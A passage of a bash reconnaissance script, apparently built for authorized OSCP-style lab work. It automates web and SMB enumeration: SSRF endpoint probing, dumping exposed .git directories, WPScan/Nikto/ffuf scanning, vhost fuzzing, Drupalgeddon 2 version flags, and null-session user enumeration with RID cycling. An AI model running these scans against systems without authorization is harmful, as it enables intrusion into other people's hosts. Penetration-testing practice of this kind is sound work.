    # ── SSRF candidate endpoints ──
    info "SSRF candidate endpoints..."
    mkdir -p ./ssrf-candidates
    cmd "for path in /fetch /proxy /load /download /image /picture /file /fetch-url /get-image; do curl $K_FLAG -s -o /dev/null -w '%{http_code}' '${BASE_URL}\${path}?url=http://127.0.0.1'; done  (→ ./ssrf-candidates/${TAG}-ssrf-detection.txt)"
    {
        for path in /fetch /proxy /load /download /image /picture /file /fetch-url /get-image; do
            STATUS=$(curl $K_FLAG -s -o /dev/null -w "%{http_code}" "${BASE_URL}${path}?url=http://127.0.0.1" --max-time 3)
            [[ "$STATUS" =~ ^(200|301|302|500)$ ]] && echo "FOUND: potential SSRF at $path (HTTP $STATUS)"
        done
    } | tee "./ssrf-candidates/${TAG}-ssrf-detection.txt" > /dev/null
    [[ -s "./ssrf-candidates/${TAG}-ssrf-detection.txt" ]] && finding "SSRF candidates → ./ssrf-candidates/${TAG}-ssrf-detection.txt"

    # ── git-dumper — auto-run if .git is exposed ──
    if grep -q "^ref:" "./curl/${TAG}-git-head.txt" 2>/dev/null; then
        finding ".git directory EXPOSED (${TAG}) — running git-dumper → ./git-dump/${TAG}/"
        mkdir -p "./git-dump/${TAG}"
        if command -v git-dumper &>/dev/null; then
            cmd "git-dumper ${BASE_URL}/.git ./git-dump/${TAG}/  (backgrounded, log → ./git-dump/${TAG}-log.txt)"
            git-dumper "${BASE_URL}/.git" "./git-dump/${TAG}/" \
                > "./git-dump/${TAG}-log.txt" 2>&1 &
            BG_PIDS+=("$!")
            BG_DESCS+=("git-dumper — $BASE_URL → ./git-dump/${TAG}/")
            info "git-dumper running [PID: $!]"
        else
            warn "git-dumper not found — run manually: git-dumper ${BASE_URL}/.git ./git-dump/${TAG}/"
            warn "  or: wget -r ${BASE_URL}/.git/ -P ./git-dump/${TAG}/"
        fi
    fi

    # ── Nmap HTTP/HTTPS scripts (background — http-enum's dir brute is the slow part) ──
    info "Nmap HTTP scripts (background)..."
    if [[ "$SCHEME" == "http" ]]; then
        cmd "nmap -p $PORT --script http-enum,http-headers,http-methods,http-title,http-robots.txt,http-git -sV $IP -oA ./nmap/${TAG}-scripts  (backgrounded)"
        nmap -p "$PORT" \
            --script http-enum,http-headers,http-methods,http-title,http-robots.txt,http-git \
            -sV "$IP" -oA "./nmap/${TAG}-scripts" &>/dev/null &
    else
        cmd "nmap -p $PORT --script ssl-cert,ssl-enum-ciphers,http-enum,http-headers,http-title -sV $IP -oA ./nmap/${TAG}-scripts  (backgrounded)"
        nmap -p "$PORT" \
            --script ssl-cert,ssl-enum-ciphers,http-enum,http-headers,http-title \
            -sV "$IP" -oA "./nmap/${TAG}-scripts" &>/dev/null &
    fi
    BG_PIDS+=("$!")
    BG_DESCS+=("Nmap HTTP scripts — ${TAG} → ./nmap/${TAG}-scripts.*")
    info "Nmap HTTP scripts running [PID: $!]"

    # ── CMS Detection (from WhatWeb JSON) ────────────────────────────────────
    local IS_WORDPRESS=false IS_DRUPAL=false
    if [[ -f "./whatweb/${TAG}.json" ]]; then
        grep -q '"WordPress"' "./whatweb/${TAG}.json" 2>/dev/null && IS_WORDPRESS=true
        grep -q '"Drupal"'    "./whatweb/${TAG}.json" 2>/dev/null && IS_DRUPAL=true
    fi

    if $IS_WORDPRESS; then
        warn "WordPress detected — launching WPScan (background)..."
        local WP_TLS=""
        [[ "$SCHEME" == "https" ]] && WP_TLS="--disable-tls-checks"
        # Pass the API token (from enum.conf) so wpscan pulls real vulnerability
        # data; without it wpscan still runs but reports no known CVEs. Kept out of
        # the logged cmd() line so the token never lands in enum.log / screenshots.
        local WP_API=""
        if [[ -n "$WPSCAN_API_TOKEN" ]]; then
            WP_API="--api-token $WPSCAN_API_TOKEN"
        else
            warn "  WPSCAN_API_TOKEN not set (enum.conf) — running without vuln DB"
        fi
        # --no-update skips the vuln-DB refresh (fast, and works with no internet) —
        # BUT wpscan aborts with "Update required ... database file is missing" if the
        # DB has never been downloaded. So only pass --no-update when a DB actually
        # exists; otherwise let wpscan bootstrap it (needs internet, one time). The DB
        # lives under $HOME/.wpscan/db — $HOME is root's here since the run is sudo, so
        # populate it the same way: `sudo wpscan --update`.
        local WP_UPDATE="--no-update"
        if ! compgen -G "${HOME}/.wpscan/db/*" > /dev/null 2>&1; then
            WP_UPDATE=""
            warn "  wpscan vuln DB not found in ${HOME}/.wpscan/db — allowing one-time update (needs internet; run 'sudo wpscan --update' to prefetch)"
        fi
        # Thread count — wpscan defaults to only 5, so plugin/theme enumeration
        # (especially mixed/aggressive) is largely serialized and slow. Bump it to
        # parallelize the probe requests. Override per-box via WPSCAN_THREADS in
        # enum.conf (lower it to ~10 for a flaky target that errors under load; a
        # higher value speeds things up but hits the target harder).
        local WP_THREADS="--max-threads ${WPSCAN_THREADS:-20}"
        # STAGED passes, cheap → expensive, run SEQUENTIALLY in one backgrounded
        # subshell (one tracked PID; Phase 6 waits on the whole chain). The point is
        # EARLY results: the quick + user passes finish fast and populate their files
        # while the slow aggressive "Checking Known Locations" pass grinds last, so you
        # can read ./wpscan/${TAG}-1-quick.txt and -2-users.txt (tail -f) long before
        # the chain completes. Each pass → its own file:
        #   1 quick       wpscan --url            (passive; version/theme/basics; no token)
        #   2 users       --enumerate u           (no token — user enum needs none)
        #   3 vp          --enumerate vp          (default/passive plugin detection) + token
        #   4 mixed       vp,vt --plugins-detection mixed                            + token
        #   5 aggressive  vp,vt,tt,cb,dbe,u,m --plugins-detection aggressive          + token
        # Token ($WP_API) only on the passes that do vuln lookups (3/4/5); quick+users
        # skip it to conserve the free token's ~25/day quota. All read-only enumeration
        # — no -P/-U password attacks (exam-safety: enumeration only, never brute force). --no-update is forced on
        # passes 2-5 since pass 1 (or a prior `sudo wpscan --update`) populates the DB;
        # only pass 1 carries $WP_UPDATE in case it must bootstrap. $WP_API/$WP_TLS are
        # unquoted so an empty value expands to nothing. No --batch (invalid flag).
        # Mirror the EXACT command for every staged pass so each can be copy-pasted
        # to re-run or dropped straight into a report. The API token is REDACTED to a
        # <API_TOKEN> placeholder (never the real secret — it must not land in
        # enum.log / screenshots); swap in your own token when re-running by hand.
        # ASCII arrows (not Unicode) so they render cleanly everywhere.
        local WP_API_SHOW=""
        [[ -n "$WPSCAN_API_TOKEN" ]] && WP_API_SHOW="--api-token <API_TOKEN>"
        info "WPScan staged passes (cheap -> expensive), run sequentially in the background:"
        cmd "wpscan --url $BASE_URL $WP_UPDATE $WP_THREADS $WP_TLS  > ./wpscan/${TAG}-1-quick.txt 2>&1"
        cmd "wpscan --url $BASE_URL --enumerate u --no-update $WP_THREADS $WP_TLS  > ./wpscan/${TAG}-2-users.txt 2>&1"
        cmd "wpscan --url $BASE_URL --enumerate vp --no-update $WP_THREADS $WP_TLS $WP_API_SHOW  > ./wpscan/${TAG}-3-vp.txt 2>&1"
        cmd "wpscan --url $BASE_URL --enumerate vp,vt --plugins-detection mixed --no-update $WP_THREADS $WP_TLS $WP_API_SHOW  > ./wpscan/${TAG}-4-mixed.txt 2>&1"
        cmd "wpscan --url $BASE_URL --enumerate vp,vt,tt,cb,dbe,u,m --plugins-detection aggressive --no-update $WP_THREADS $WP_TLS $WP_API_SHOW  > ./wpscan/${TAG}-5-aggressive.txt 2>&1"
        {
            wpscan --url "$BASE_URL" $WP_UPDATE $WP_THREADS $WP_TLS \
                > "./wpscan/${TAG}-1-quick.txt" 2>&1
            wpscan --url "$BASE_URL" --enumerate u --no-update $WP_THREADS $WP_TLS \
                > "./wpscan/${TAG}-2-users.txt" 2>&1
            wpscan --url "$BASE_URL" --enumerate vp --no-update $WP_THREADS $WP_TLS $WP_API \
                > "./wpscan/${TAG}-3-vp.txt" 2>&1
            wpscan --url "$BASE_URL" --enumerate vp,vt --plugins-detection mixed --no-update $WP_THREADS $WP_TLS $WP_API \
                > "./wpscan/${TAG}-4-mixed.txt" 2>&1
            wpscan --url "$BASE_URL" --enumerate vp,vt,tt,cb,dbe,u,m --plugins-detection aggressive --no-update $WP_THREADS $WP_TLS $WP_API \
                > "./wpscan/${TAG}-5-aggressive.txt" 2>&1
        } &
        BG_PIDS+=("$!")
        BG_DESCS+=("WPScan staged (quick->users->vp->mixed->aggressive) - $BASE_URL -> ./wpscan/${TAG}-*.txt")
        info "WPScan staged chain running [PID: $!] - early passes (-1-quick, -2-users) populate first; tail -f to watch"
    fi

    if $IS_DRUPAL; then
        warn "Drupal detected — launching droopescan (background)..."
        cmd "droopescan scan drupal -u $BASE_URL --threads 8  (backgrounded → ./droopescan/${TAG}-results.txt)"
        droopescan scan drupal -u "$BASE_URL" --threads 8 \
            > "./droopescan/${TAG}-results.txt" 2>&1 &
        BG_PIDS+=("$!")
        BG_DESCS+=("droopescan — $BASE_URL → ./droopescan/${TAG}-results.txt")
        info "droopescan running [PID: $!]"

        # Version check from CHANGELOG + Drupalgeddon 2 alert
        local CHLOG="./curl/${TAG}-changelog.txt"
        if [[ -f "$CHLOG" ]] && grep -q "Drupal" "$CHLOG" 2>/dev/null; then
            local DRUPAL_VER
            DRUPAL_VER=$(grep -oP 'Drupal \K[0-9]+\.[0-9]+' "$CHLOG" | head -1)
            if [[ -n "$DRUPAL_VER" ]]; then
                warn "Drupal version from CHANGELOG: $DRUPAL_VER"
                local V_MAJ V_MIN
                V_MAJ=$(echo "$DRUPAL_VER" | cut -d. -f1)
                V_MIN=$(echo "$DRUPAL_VER" | cut -d. -f2)
                if { [[ "$V_MAJ" -eq 7 && "$V_MIN" -lt 58 ]] || \
                     [[ "$V_MAJ" -eq 8 && "$V_MIN" -lt 5  ]]; }; then
                    echo -e "${RED}[!!!] Drupal $DRUPAL_VER is likely VULNERABLE to Drupalgeddon 2 (CVE-2018-7600)${NC}"
                    echo -e "${RED}[!!!] searchsploit drupal ${V_MAJ}${NC}"
                    finding "Drupal $DRUPAL_VER (${TAG}) likely VULNERABLE to Drupalgeddon 2 (CVE-2018-7600) — verify with: searchsploit drupal ${V_MAJ}"
                fi
            fi
        fi
    fi

    # CMSeeK — always run if installed (detects any CMS)
    local CMSEEK="/usr/share/cmseek/cmseek.py"
    if [[ -f "$CMSEEK" ]]; then
        info "CMSeeK — CMS detection (background)..."
        cmd "python3 $CMSEEK -u $BASE_URL --batch -r  (backgrounded → ./cmseek/${TAG}-results.txt)"
        python3 "$CMSEEK" -u "$BASE_URL" --batch -r \
            > "./cmseek/${TAG}-results.txt" 2>&1 &
        BG_PIDS+=("$!")
        BG_DESCS+=("CMSeeK — $BASE_URL → ./cmseek/${TAG}-results.txt")
        info "CMSeeK running [PID: $!]"
    fi

    # ── API endpoint probe — status check on common paths ──
    info "API endpoint probe (status codes)..."
    cmd "for API_PATH in /api /api/v1 /api/v2 /api/v3 /swagger.json /swagger-ui.html /openapi.json /api-docs /graphql /graphiql /rest /v1 /v2; do curl $K_FLAG -s -o /dev/null -w '%{http_code}' ${BASE_URL}\${API_PATH}; done  (non-404 bodies → ./api/, summary → ./api/${TAG}-probe.txt)"
    {
        for API_PATH in /api /api/v1 /api/v2 /api/v3 \
                        /swagger.json /swagger-ui.html /openapi.json \
                        /api-docs /graphql /graphiql /rest /v1 /v2; do
            STATUS=$(curl $K_FLAG -s -o /dev/null -w "%{http_code}" \
                --max-time 5 "${BASE_URL}${API_PATH}" 2>/dev/null || echo "ERR")
            echo "$STATUS  $API_PATH"
            if [[ "$STATUS" =~ ^(200|201|301|302|401|403)$ ]]; then
                warn "  API found: ${API_PATH} [HTTP $STATUS]"
                curl $K_FLAG -s --max-time 10 "${BASE_URL}${API_PATH}" \
                    > "./api/${TAG}${API_PATH//\//-}.txt" 2>/dev/null || true
            fi
        done
    } | tee "./api/${TAG}-probe.txt" > /dev/null
    log "API probe → ./api/${TAG}-probe.txt  (non-404 responses saved)"

    # ── Redirect-bust: for every 3xx the probe above found, resolve where it
    # actually points and auto-fuzz that target. Reads the probe file we just wrote
    # (NOT inside the loop above — that loop runs inside a `{ } | tee` pipeline,
    # which bash runs in a subshell, so BG_PIDS/BG_DESCS appends there wouldn't
    # reach Phase 6). Each launch is a self-contained background job that writes
    # its own finding() the moment IT finishes, so an early kill of the whole run
    # never loses a result that already landed on disk.
    # Deliberately lightweight: this follows up on ONE already-identified redirect
    # target, not a second full crawl — RAFT_SMALL + one recursion level, so it never
    # competes with the concurrent gobuster-full/feroxbuster medium-wordlist passes
    # for the same host's CPU/network budget.
    if [[ -f "$RAFT_SMALL" ]]; then
        while IFS= read -r REDIR_PATH; do
            RAW_LOC=$(curl $K_FLAG -sI --max-time 5 "${BASE_URL}${REDIR_PATH}" 2>/dev/null \
                | grep -i '^location:' | tail -1 | sed -E 's/^[Ll]ocation:[[:space:]]*//; s/[\r\n]+$//')
            [[ -z "$RAW_LOC" ]] && continue
            if [[ "$RAW_LOC" =~ ^https?:// ]]; then
                TARGET="$RAW_LOC"
            elif [[ "$RAW_LOC" == /* ]]; then
                TARGET="${BASE_URL}${RAW_LOC}"
            else
                REDIR_DIR=$(dirname "$REDIR_PATH")
                [[ "$REDIR_DIR" == "/" ]] && REDIR_DIR=""
                TARGET="${BASE_URL}${REDIR_DIR}/${RAW_LOC}"
            fi
            # Strip a trailing filename (e.g. .../openapi.json) so we fuzz the
            # directory it lives in, not try to append FUZZ to a file.
            [[ "$TARGET" =~ \.[A-Za-z0-9]+$ ]] && TARGET=$(dirname "$TARGET")
            TARGET="${TARGET%/}"

            # The redirect often points at a hostname we have no way to resolve
            # (no DOMAIN arg, not in /etc/hosts — e.g. nginx's server_name
            # canonical-host redirect). Rather than depend on DNS, or auto-write
            # an arbitrary discovered name into /etc/hosts (OSCP reuses names —
            # see add_host_entry's collision-safe logic above), connect to
            # $IP directly and spoof the Host header: the same trick the vhost
            # bare-FUZZ pass below uses to sidestep resolution entirely.
            TARGET_HOST=$(printf '%s' "$TARGET" | sed -E 's#^https?://([^/:]+).*#\1#')
            FETCH_TARGET="$TARGET"
            HOST_HDR=()
            HOST_HDR_DISP=""
            if [[ "$TARGET_HOST" != "$IP" ]]; then
                TARGET_REST=$(printf '%s' "$TARGET" | sed -E 's#^https?://[^/]*##')
                FETCH_TARGET="${SCHEME}://${IP}${TARGET_REST}"
                HOST_HDR=(-H "Host: ${TARGET_HOST}")
                HOST_HDR_DISP="-H 'Host: ${TARGET_HOST}' "
            fi

            SLUG="${REDIR_PATH//\//-}"
            OUT="./ffuf-api/${TAG}${SLUG}.csv"
            if should_skip "$OUT"; then
                log "[cached] Redirect-bust present → $OUT"
                continue
            fi
            finding "API path ${REDIR_PATH} redirects → ${TARGET} (${TAG}) — auto-busting the resolved target; verify by hand"
            if command -v ffuf &>/dev/null; then
                cmd "ffuf -w $RAFT_SMALL -u ${FETCH_TARGET}/FUZZ ${HOST_HDR_DISP}-e php,txt,html,json,bak,zip,conf,log -r -recursion -recursion-depth 1 $K_FLAG -fc 404 -s -of csv -o $OUT  (backgrounded)"
                { setsid ffuf -w "$RAFT_SMALL" -u "${FETCH_TARGET}/FUZZ" \
                       "${HOST_HDR[@]}" \
                       -e php,txt,html,json,bak,zip,conf,log \
                       -r -recursion -recursion-depth 1 \
                       $K_FLAG -fc 404 -s \
                       -of csv -o "$OUT" </dev/null 2>/dev/null
                  [[ -s "$OUT" ]] && finding "ffuf found paths under redirected ${REDIR_PATH} (${TAG}) → ${OUT}"
                } &>/dev/null &
            else
                cmd "gobuster dir -u $FETCH_TARGET -w $RAFT_SMALL ${HOST_HDR_DISP}-x php,txt,html,json,bak,zip,conf,log -b 403,404 -r $K_FLAG -t 40 -q -o $OUT  (backgrounded, ffuf not found)"
                { gobuster dir -u "$FETCH_TARGET" -w "$RAFT_SMALL" \
                       "${HOST_HDR[@]}" \
                       -x php,txt,html,json,bak,zip,conf,log \
                       -b 403,404 -r $K_FLAG -t 40 -q \
                       -o "$OUT" 2>/dev/null
                  [[ -s "$OUT" ]] && finding "gobuster found paths under redirected ${REDIR_PATH} (${TAG}) → ${OUT}"
                } &>/dev/null &
            fi
            BG_PIDS+=("$!")
            BG_DESCS+=("Redirect-bust ${REDIR_PATH} → ${TARGET} (${TAG}) → ${OUT}")
            info "Redirect-bust for ${REDIR_PATH} → ${TARGET} running [PID: $!]"
        done < <(grep -E '^(301|302)  ' "./api/${TAG}-probe.txt" | awk '{print $2}')
    fi

    # ── CeWL — custom wordlist from site content (background) ──
    info "CeWL — custom wordlist from site (background)..."
    cmd "cewl $BASE_URL -d 3 -m 5 -w ./cewl/${TAG}-wordlist.txt  (backgrounded)"
    cewl "$BASE_URL" -d 3 -m 5 -w "./cewl/${TAG}-wordlist.txt" &>/dev/null &
    BG_PIDS+=("$!")
    BG_DESCS+=("CeWL — $BASE_URL → ./cewl/${TAG}-wordlist.txt")
    info "CeWL running [PID: $!] — use wordlist for targeted gobuster after completion"

    # ── Gobuster — quick dir scan (background, fast wordlist) ──
    if [[ -f "$RAFT_SMALL" ]]; then
        info "Gobuster — quick directory scan (raft-small, background)..."
        cmd "gobuster dir -u $BASE_URL -w $RAFT_SMALL -x php,txt,html,asp,aspx,bak,zip,conf,log -b 403,404 -r $K_FLAG -t 40 -q -o ./gobuster/${TAG}-quick.txt  (backgrounded)"
        gobuster dir -u "$BASE_URL" \
            -w "$RAFT_SMALL" \
            -x php,txt,html,asp,aspx,bak,zip,conf,log \
            -b 403,404 \
            -r $K_FLAG -t 40 -q \
            -o "./gobuster/${TAG}-quick.txt" &>/dev/null &
        BG_PIDS+=("$!")
        BG_DESCS+=("Gobuster quick — $BASE_URL → ./gobuster/${TAG}-quick.txt")
        info "Gobuster quick running [PID: $!]"
    fi

    # ── Full medium-wordlist directory scan (background) ──
    # feroxbuster is preferred: with --redirects it covers everything gobuster-full
    # would find at depth 1 PLUS recurses deeper — running both against the SAME
    # medium wordlist at the same time was pure redundant load on the target for no
    # extra coverage. gobuster-full is now only the fallback when feroxbuster isn't
    # installed, matching the ffuf/gobuster vhost fallback pattern above.
    if command -v feroxbuster &>/dev/null && [[ -f "$DIR_MEDIUM" ]]; then
        if should_skip "./feroxbuster/${TAG}-recursive.txt"; then
            log "[cached] Feroxbuster present → ./feroxbuster/${TAG}-recursive.txt"
        else
            info "Feroxbuster — recursive scan (background)..."
            # No -x: extension-guessing is already covered cheaply by the raft-small
            # quick pass (gobuster-quick, above) and the dedicated backup/config-file
            # sweeps. Appending every extension to all ~220k medium-wordlist words
            # multiplies this pass ~9x for little extra yield — this pass's job is
            # path/directory breadth, not filename-guessing on a huge generic list.
            cmd "feroxbuster -u $BASE_URL -w $DIR_MEDIUM --redirects $K_FLAG --depth 3 -q -o ./feroxbuster/${TAG}-recursive.txt  (backgrounded)"
            setsid feroxbuster -u "$BASE_URL" \
                -w "$DIR_MEDIUM" \
                --redirects \
                $K_FLAG --depth 3 -q \
                -o "./feroxbuster/${TAG}-recursive.txt" </dev/null &>/dev/null &
            BG_PIDS+=("$!")
            BG_DESCS+=("Feroxbuster — $BASE_URL → ./feroxbuster/${TAG}-recursive.txt")
            info "Feroxbuster running [PID: $!]"
        fi
    elif [[ -f "$DIR_MEDIUM" ]]; then
        if should_skip "./gobuster/${TAG}-full.txt"; then
            log "[cached] Gobuster full present → ./gobuster/${TAG}-full.txt"
        else
            info "feroxbuster not found — gobuster full directory scan fallback (medium, background)..."
            # No -x — same rationale as the feroxbuster branch above: extension
            # guessing on the full ~220k medium wordlist costs ~9x the requests for
            # little extra yield over the raft-small quick pass + backup/config sweeps.
            cmd "gobuster dir -u $BASE_URL -w $DIR_MEDIUM -b 403,404 -r $K_FLAG -t 40 -q -o ./gobuster/${TAG}-full.txt  (backgrounded, ferox not found)"
            gobuster dir -u "$BASE_URL" \
                -w "$DIR_MEDIUM" \
                -b 403,404 \
                -r $K_FLAG -t 40 -q \
                -o "./gobuster/${TAG}-full.txt" &>/dev/null &
            BG_PIDS+=("$!")
            BG_DESCS+=("Gobuster full (ferox fallback) — $BASE_URL → ./gobuster/${TAG}-full.txt")
            info "Gobuster full running [PID: $!]"
        fi
    fi

    # ── Nikto (background) ──
    if should_skip "./nikto/${TAG}-results.txt"; then
        log "[cached] Nikto present → ./nikto/${TAG}-results.txt"
    else
        info "Nikto — vulnerability scan (background)..."
        if [[ "$SCHEME" == "https" ]]; then
            cmd "nikto -h $BASE_URL -ssl -output ./nikto/${TAG}-results.txt  (backgrounded)"
            setsid nikto -h "$BASE_URL" -ssl -output "./nikto/${TAG}-results.txt" </dev/null &>/dev/null &
        else
            cmd "nikto -h $BASE_URL -output ./nikto/${TAG}-results.txt  (backgrounded)"
            setsid nikto -h "$BASE_URL" -output "./nikto/${TAG}-results.txt" </dev/null &>/dev/null &
        fi
        BG_PIDS+=("$!")
        BG_DESCS+=("Nikto — $BASE_URL → ./nikto/${TAG}-results.txt")
        info "Nikto running [PID: $!]"
    fi

    # ── Vhost discovery ──
    # Target the IP directly with a spoofed Host header, so this does NOT rely on
    # /etc/hosts resolving $DOMAIN — important when a name collides across boxes.
    # The bare single-label pass (Host: FUZZ) runs whenever a wordlist exists — it
    # needs no domain and catches single-label vhosts (the IIS "403 on root" case).
    # The FUZZ.<domain> pass is added only when a domain/realm is known. ffuf's -ac
    # auto-filters the default/baseline response; gobuster is the fallback (its
    # --append-domain pass needs $DOMAIN resolvable in /etc/hosts).
    if [[ -f "$VHOST_WL" ]]; then
        mkdir -p ./vhosts
        local VHOST_URL="${SCHEME}://${IP}"
        [[ "$PORT" != "80" && "$PORT" != "443" ]] && VHOST_URL="${VHOST_URL}:${PORT}"
        if command -v ffuf &>/dev/null; then
            info "ffuf vhost enum (bare FUZZ${DOMAIN:+ + FUZZ.${DOMAIN}}, baseline auto-filtered, background)..."
            # bare single-label pass — always
            cmd "ffuf -w $VHOST_WL -u ${VHOST_URL}/ -H 'Host: FUZZ' -ac -s -of csv -o ./vhosts/${TAG}-bare.csv  (backgrounded)"
            setsid ffuf -w "$VHOST_WL" -u "${VHOST_URL}/" -H "Host: FUZZ" \
                -ac -s -of csv -o "./vhosts/${TAG}-bare.csv" </dev/null &>/dev/null &
            BG_PIDS+=("$!")
            BG_DESCS+=("ffuf vhost bare FUZZ — ${VHOST_URL} → ./vhosts/${TAG}-bare.csv")
            # FUZZ.<domain> pass — only when a domain/realm is known
            if [[ -n "$DOMAIN" ]]; then
                cmd "ffuf -w $VHOST_WL -u ${VHOST_URL}/ -H 'Host: FUZZ.${DOMAIN}' -ac -s -of csv -o ./vhosts/${TAG}-dotdomain.csv  (backgrounded)"
                setsid ffuf -w "$VHOST_WL" -u "${VHOST_URL}/" -H "Host: FUZZ.${DOMAIN}" \
                    -ac -s -of csv -o "./vhosts/${TAG}-dotdomain.csv" </dev/null &>/dev/null &
                BG_PIDS+=("$!")
                BG_DESCS+=("ffuf vhost FUZZ.${DOMAIN} — ${VHOST_URL} → ./vhosts/${TAG}-dotdomain.csv")
            fi
            info "ffuf vhost passes running"
        else
            info "ffuf not found — gobuster vhost fallback..."
            # bare pass (Host: WORD) against the IP — always
            cmd "gobuster vhost -u $VHOST_URL -w $VHOST_WL $K_FLAG -q -o ./vhosts/${TAG}-gobuster-bare.txt  (backgrounded)"
            gobuster vhost -u "$VHOST_URL" \
                -w "$VHOST_WL" \
                $K_FLAG -q \
                -o "./vhosts/${TAG}-gobuster-bare.txt" &>/dev/null &
            BG_PIDS+=("$!")
            BG_DESCS+=("Gobuster vhost bare — ${VHOST_URL} → ./vhosts/${TAG}-gobuster-bare.txt")
            # FUZZ.<domain> pass — needs $DOMAIN resolvable in /etc/hosts
            if [[ -n "$DOMAIN" ]]; then
                local GB_HOST="${SCHEME}://${DOMAIN}"
                [[ "$PORT" != "80" && "$PORT" != "443" ]] && GB_HOST="${GB_HOST}:${PORT}"
                cmd "gobuster vhost -u $GB_HOST -w $VHOST_WL --append-domain $K_FLAG -q -o ./vhosts/${TAG}-gobuster-dotdomain.txt  (backgrounded)"
                gobuster vhost -u "$GB_HOST" \
                    -w "$VHOST_WL" \
                    --append-domain \
                    $K_FLAG -q \
                    -o "./vhosts/${TAG}-gobuster-dotdomain.txt" &>/dev/null &
                BG_PIDS+=("$!")
                BG_DESCS+=("Gobuster vhost ${DOMAIN} — ${GB_HOST} → ./vhosts/${TAG}-gobuster-dotdomain.txt")
            fi
        fi
    fi
}

# Decide http vs https for a web port from nmap's -sV service detection, instead of
# trusting the port number. Many services run TLS on a "plaintext" port — Cockpit on
# 9090, assorted apps on 8080/8000/etc. — and nmap -sV marks those "ssl/http" (or
# "https"/"ssl|http" in gnmap). If nmap saw ssl/tls → https; if it saw plain http →
# http; otherwise fall back to the list's default. Checks every nmap -sV file we may
# have written (quick/full/targeted) so Phase 4b's new ports are covered too.
web_scheme() {
    local port="$1" default="$2" line blk
    # Read the host-wide nmap scans by ABSOLUTE path: a prior pdir may have cd'd us
    # into a per-port subdir, so a relative ./nmap/ would miss these (they live in
    # $IPDIR/nmap/, not $IPDIR/<port>/nmap/). quick = -sC -sV top1000; the targeted-*
    # files add Phase 4's -sC -sV on full-scan ports (none of these exist yet on the
    # first Phase 3 pass except quick — grep just skips the missing ones).
    local Q="$IPDIR/nmap/quick.nmap" TA="$IPDIR/nmap/targeted-all.nmap" TN="$IPDIR/nmap/targeted-new.nmap"
    # The port's own -sV line (service/version), first match across those scans.
    line=$(grep -hiE "^${port}/tcp[[:space:]]+open" "$Q" "$TA" "$TN" 2>/dev/null | head -1)
    # The indented "| script:" output beneath that port (http-title etc.), same files.
    blk=$(awk -v p="^${port}/tcp[[:space:]]" '
            $0 ~ p {grab=1; next}
            grab && /^[0-9]+\/tcp[[:space:]]/ {grab=0}
            grab && /^\|/ {print}
          ' "$Q" "$TA" "$TN" 2>/dev/null)
    # TLS on THIS port, three ways, any one is enough:
    #   1. nmap tagged the service ssl/tls/https (e.g. "ssl/http")
    #   2. a TLS-only service nmap named (Cockpit always speaks https on its port)
    #   3. it redirected us to https on the SAME port (Cockpit's plaintext 301)
    # A plain site that just 301s :80 → its :443 is NOT flipped — that redirect
    # targets a different port, so the :${port} anchor below won't match it.
    if   echo "$line" | grep -qiE 'open[[:space:]]+(ssl|tls|https)'; then echo "https"
    elif echo "$line" | grep -qiE 'cockpit';                         then echo "https"
    elif echo "$blk"  | grep -qiE "redirect to https://[^/]*:${port}(/|[[:space:]]|$)"; then echo "https"
    elif echo "$line" | grep -qiE 'open[[:space:]]+http';            then echo "http"
    else echo "$default"; fi
}

# ─── SMB (139 / 445) ─────────────────────────────────────────────────────────
if has_port 445 || has_port 139; then
    section "SMB — Ports 139/445"
    pdir 445
    mkdir -p ./smbclient ./smbmap ./nxc ./enum4linux ./rpcclient

    info "Nmap SMB enumeration scripts..."
    cmd "nmap -p 139,445 --script smb-enum-shares,smb-enum-users,smb-security-mode,smb-os-discovery -sV $IP -oA ./nmap/smb-enum"
    nmap -p 139,445 \
        --script smb-enum-shares,smb-enum-users,smb-security-mode,smb-os-discovery \
        -sV "$IP" -oA ./nmap/smb-enum
    log "Nmap SMB enum → ./nmap/smb-enum.*"

    info "Nmap SMB vulnerability scan (EternalBlue etc.)..."
    cmd "nmap -p 445 --script 'smb-vuln-*' $IP -oA ./nmap/smb-vulns"
    nmap -p 445 --script "smb-vuln-*" "$IP" -oA ./nmap/smb-vulns
    log "Nmap SMB vulns → ./nmap/smb-vulns.*"
    grep -qiE "VULNERABLE" ./nmap/smb-vulns.nmap 2>/dev/null \
        && finding "nmap flagged an SMB vuln (port 445) → ./445/nmap/smb-vulns.nmap"

    info "NXC — SMB info, signing, null session..."
    cmd "nxc smb $IP"
    nxc smb "$IP" 2>/dev/null | tee ./nxc/smb-info.txt || true
    cmd "nxc smb $IP -u '' -p '' --shares"
    nxc smb "$IP" -u '' -p '' --shares 2>/dev/null | tee ./nxc/smb-null-shares.txt || true
    cmd "nxc smb $IP -u 'guest' -p '' --shares"
    nxc smb "$IP" -u 'guest' -p '' --shares 2>/dev/null | tee ./nxc/smb-guest-shares.txt || true
    cmd "nxc smb $IP -u '' -p '' --users"
    nxc smb "$IP" -u '' -p '' --users 2>/dev/null | tee ./nxc/smb-null-users.txt || true
    log "NXC → ./nxc/smb-*.txt"
    grep -qiE "READ|WRITE" ./nxc/smb-null-shares.txt 2>/dev/null \
        && finding "SMB null-session share access (port 445) → ./445/nxc/smb-null-shares.txt"
    grep -qiE "READ|WRITE" ./nxc/smb-guest-shares.txt 2>/dev/null \
        && finding "SMB guest share access (port 445) → ./445/nxc/smb-guest-shares.txt"

    # rpcclient — null-session user/group enumeration (item 6). Enumeration only.
    info "rpcclient — null-session user/group enumeration..."
    cmd "rpcclient -U '' -N $IP -c 'enumdomusers;querydispinfo;enumdomgroups;enumdomains;getdompwinfo'"
    rpcclient -U "" -N "$IP" \
        -c "enumdomusers;querydispinfo;enumdomgroups;enumdomains;getdompwinfo" \
        2>/dev/null | tee ./rpcclient/null-enum.txt || true
    log "rpcclient → ./rpcclient/null-enum.txt"
    grep -qi "user:" ./rpcclient/null-enum.txt 2>/dev/null \
        && finding "rpcclient null session enumerated domain users (port 445) → ./445/rpcclient/null-enum.txt"

    # RID cycling via nxc — resolves SIDs to usernames over a null session (item 6).
    # Skip-if-already-known: RID cycling exists to recover usernames when direct
    # enumeration (enumdomusers) is blocked by RestrictAnonymous but SID→name lookups
    # still work. If rpcclient's null-session enumdomusers (above) already returned
    # real users, cycling every RID to re-derive the same accounts is redundant
    # traffic/log noise against the DC for no new information.
    if [[ "$FORCE" == false ]] && grep -qi "user:" ./rpcclient/null-enum.txt 2>/dev/null; then
        log "[skip] NXC RID cycling — rpcclient enumdomusers already returned domain users → ./445/rpcclient/null-enum.txt (use --force to run anyway)"
    else
        info "NXC — RID cycling (null session username enumeration)..."
        cmd "nxc smb $IP -u '' -p '' --rid-brute"
